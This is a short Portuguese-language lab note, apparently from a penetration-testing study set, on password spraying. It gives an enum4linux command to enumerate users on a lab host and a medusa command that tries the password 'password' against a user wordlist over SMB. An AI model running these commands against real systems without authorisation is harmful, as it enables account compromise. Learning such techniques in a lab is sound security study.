# Password Spraying

Enumeração:

```bash
enum4linux 192.168.56.101
```

Password Spraying:

```bash
medusa -h 192.168.56.101 -U ../wordlists/usuarios.txt -p password -M smbnt
```

Objetivo:

Testar uma mesma senha em diversos usuários.
